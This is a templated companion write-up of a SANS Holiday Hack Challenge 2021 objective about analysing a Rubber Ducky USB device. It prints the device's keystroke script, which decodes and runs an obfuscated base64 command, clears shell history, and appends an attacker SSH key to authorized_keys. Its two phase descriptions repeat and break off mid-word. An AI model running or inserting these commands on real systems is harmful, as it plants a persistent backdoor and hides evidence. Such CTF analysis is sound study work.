# OBJECTIVE 5 - Strange USB Device

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25548C6F0DDDE043`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2021
> Original path: OBJECTIVE 05 - Strange USB Device.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2005%20-%20Strange%20USB%20Device.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2021
**Difficulty:** 

## Description

Assist the elves in reverse engineering the strange USB device. Visit Santa’s Talks Floor and hit up Jewel Loggins for advice.

## Concept

Assist the elves in reverse engineering the strange USB device. Visit Santa’s Talks Floor and hit up Jewel Loggins for advice.

## Objective

Reproduce the documented solution for OBJECTIVE 5 - Strange USB Device and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE :
- PROCEDURE : (command 2)

## Tools

python, file

## Phases

### analysis: PROCEDURE :

The Strange USB Device is located on the 2nd floor in the Speaker Un-Preparedness Room (by the vending machine). At first glance there is a file inject.bin in the /mnt/USBDEVICE/ directory, the contents of which appear to be unreadable. From the hints and narrative, I know that this is some kind of Rubber Ducky USB device mounted to the terminal. Conveniently we also find mallard.py That hash at the start of the file is particularly interesting – it also seems to be followed by some handy instru

```python
DELAY 200
STRING echo ==gCzlXZr9FZlpXay9Ga0VXYvg2cz5yL+BiP+AyJt92YuIXZ39Gd0N3byZ2ajFmau4WdmxGbvJHdAB3bvd2Ytl3ajlGILFESV1mWVN2SChVYTp1VhNlRyQ1UkdFZopkbS1EbHpFSwdlVRJlRVNFdwM2SGVEZnRTaihmVXJ2ZRhVWvJFSJBTOtJ2ZV12YuVlMkd2dTVGb0dUSJ5UMVdGNXl1ZrhkYzZ0ValnQDRmd1cUS6x2RJpHbHFWVClHZOpVVTpnWwQFdSdEVIJlRS9GZyoVcKJTVzwWMkBDcWFGdW1GZvJFSTJHZIdlWKhkU14UbVBSYzJXLoN3cnAyboNWZ | rev | base64 -d | bash
ENTER
DELAY 600
STRING history -c && rm .bash_history && exit
ENTER
DELAY 600
GUI q
```

### analysis: PROCEDURE : (command 2)

The Strange USB Device is located on the 2nd floor in the Speaker Un-Preparedness Room (by the vending machine). At first glance there is a file inject.bin in the /mnt/USBDEVICE/ directory, the contents of which appear to be unreadable. From the hints and narrative, I know that this is some kind of Rubber Ducky USB device mounted to the terminal. Conveniently we also find mallard.py That hash at the start of the file is particularly interesting – it also seems to be followed by some handy instru

```bash
echo 'ssh-rsa UmN5RHJZWHdrSHRodmVtaVp0d1l3U2JqZ2doRFRHTGRtT0ZzSUZNdyBUaGlzIGlzIG5vdCByZWFsbHkgYW4gU1NIIGtleSwgd2UncmUgbm90IHRoYXQgbWVhbi4gdEFKc0tSUFRQVWpHZGlMRnJhdWdST2FSaWZSaXBKcUZmUHAK ickymcgoop@trollfun.jackfrosttower.com' >> ~/.ssh/authorized_keys
```

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2021`
- Path: `OBJECTIVE 05 - Strange USB Device.md`
- Commit: `c4aa4494b21d750b8922b0385edba9eb388ec02b`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2005%20-%20Strange%20USB%20Device.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
